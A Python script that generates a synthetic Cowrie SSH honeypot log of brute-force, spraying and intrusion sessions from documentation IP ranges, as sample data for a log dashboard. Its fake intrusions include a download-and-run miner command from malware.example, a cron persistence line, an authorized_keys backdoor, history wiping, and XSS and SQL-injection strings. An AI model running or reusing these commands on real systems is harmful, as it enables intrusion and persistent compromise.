"""Write a made-up Cowrie log, so the project can be tried without a server.

Every IP address comes from a range reserved for documentation (RFC 5737),
so none of them belongs to a real person or computer.

Run:  python tools/make_sample_log.py
"""
import json
import random
from datetime import datetime, timedelta, timezone
from pathlib import Path

OUTPUT = Path(__file__).parent.parent / "sample" / "cowrie-sample.json"
START = datetime(2026, 12, 1, tzinfo=timezone.utc)

# A fixed seed makes the "random" log identical every time it is generated.
rng = random.Random(2026)

COMMON_LOGINS = [
    ("root", "123456"), ("root", "password"), ("root", "admin"), ("root", "root"),
    ("admin", "admin"), ("admin", "123456"), ("admin", "password"),
    ("ubuntu", "ubuntu"), ("test", "test"), ("pi", "raspberry"),
    ("oracle", "oracle"), ("postgres", "postgres"), ("user", "123456"),
]
SPRAY_USERS = ["alice", "bob", "carol", "dave", "erin", "frank", "grace", "heidi",
               "ivan", "judy", "mallory", "niaj", "olivia", "peggy", "rupert"]
CLIENTS = ["SSH-2.0-Go", "SSH-2.0-libssh2_1.10.0", "SSH-2.0-PuTTY_Release_0.78"]

events = []


def add(session, ip, when, eventid, **fields):
    events.append({
        "eventid": eventid, "src_ip": ip, "session": session,
        "timestamp": when.strftime("%Y-%m-%dT%H:%M:%S.%fZ"),
        "sensor": "sample", **fields,
    })


def visit(ip, when, logins=(), success=None, commands=(), download=None, relays=(), gap=3):
    """Add one connection: connect, try logins, maybe run commands, leave."""
    session = f"{rng.getrandbits(48):012x}"
    start = when
    add(session, ip, when, "cowrie.session.connect", src_port=rng.randint(30000, 60000),
        dst_port=2222, protocol="ssh")
    when += timedelta(milliseconds=400)
    add(session, ip, when, "cowrie.client.version", version=rng.choice(CLIENTS))
    for username, password in logins:
        when += timedelta(seconds=gap, milliseconds=rng.randint(0, 900))
        add(session, ip, when, "cowrie.login.failed", username=username, password=password)
    if success:
        when += timedelta(seconds=gap)
        add(session, ip, when, "cowrie.login.success", username=success[0], password=success[1])
    for command in commands:
        when += timedelta(seconds=rng.randint(1, 4))
        add(session, ip, when, "cowrie.command.input", input=command)
    if download:
        when += timedelta(seconds=2)
        add(session, ip, when, "cowrie.session.file_download", url=download,
            shasum=f"{rng.getrandbits(256):064x}")
    for target, port in relays:
        when += timedelta(seconds=1)
        add(session, ip, when, "cowrie.direct-tcpip.request", dst_ip=target, dst_port=port)
    when += timedelta(seconds=2)
    add(session, ip, when, "cowrie.session.closed",
        duration_ms=int((when - start).total_seconds() * 1000))


def random_time(day):
    return START + timedelta(days=day, seconds=rng.randint(0, 86399))


# Background noise: many addresses, each trying a few common logins.
noise_ips = [f"192.0.2.{n}" for n in rng.sample(range(1, 255), 40)]
for day in range(14):
    for _ in range(rng.randint(8, 20)):
        visit(rng.choice(noise_ips), random_time(day),
              logins=rng.choices(COMMON_LOGINS, k=rng.randint(0, 3)))

# One attacker guessing root's password hundreds of times, on three days.
for day in (3, 4, 9):
    when = START + timedelta(days=day, hours=2)
    for batch in range(25):
        visit("203.0.113.45", when, gap=1,
              logins=[("root", f"{rng.choice(['pass', 'root', 'qwerty', 'admin'])}{rng.randint(1, 9999)}")
                      for _ in range(5)])
        when += timedelta(seconds=12)

# One attacker trying the same password against many accounts (spraying).
when = START + timedelta(days=6, hours=11)
for name in SPRAY_USERS:
    visit("198.51.100.23", when, logins=[(name, "Summer2026!")])
    when += timedelta(seconds=20)

# Attackers who got in and ran commands.
visit("203.0.113.45", START + timedelta(days=9, hours=2, minutes=20),
      success=("root", "admin123"),
      commands=["uname -a", "cat /proc/cpuinfo | grep name | wc -l",
                "cd /tmp; wget http://malware.example/miner.sh; chmod +x miner.sh; ./miner.sh",
                "(crontab -l; echo '*/5 * * * * /tmp/miner.sh') | crontab -", "history -c"],
      download="http://malware.example/miner.sh")
visit("198.51.100.77", START + timedelta(days=11, hours=17),
      logins=[("root", "root")], success=("root", "1234"),
      commands=["whoami", "ps aux", "ls -la /root",
                "echo 'ssh-rsa AAAAEXAMPLE attacker' >> ~/.ssh/authorized_keys"])
visit("198.51.100.140", START + timedelta(days=12, hours=5), success=("pi", "raspberry"),
      commands=["ip addr", "useradd -m support"])

# An attacker who sends a web page script as a username. The dashboard must
# show this as plain text and never run it.
visit("198.51.100.200", START + timedelta(days=12, hours=8),
      logins=[("<script>alert('xss')</script>", "' OR '1'='1")])

# An attacker who runs nothing, but asks the server to pass on email.
visit("198.51.100.61", START + timedelta(days=10, hours=9), success=("admin", "admin"),
      relays=[("mail.example", 25)] * 12 + [("web.example", 443)] * 4)

events.sort(key=lambda event: event["timestamp"])
OUTPUT.parent.mkdir(exist_ok=True)
with OUTPUT.open("w", encoding="utf-8", newline="\n") as file:
    for event in events:
        file.write(json.dumps(event) + "\n")
print(f"Wrote {len(events)} made-up events to {OUTPUT}")
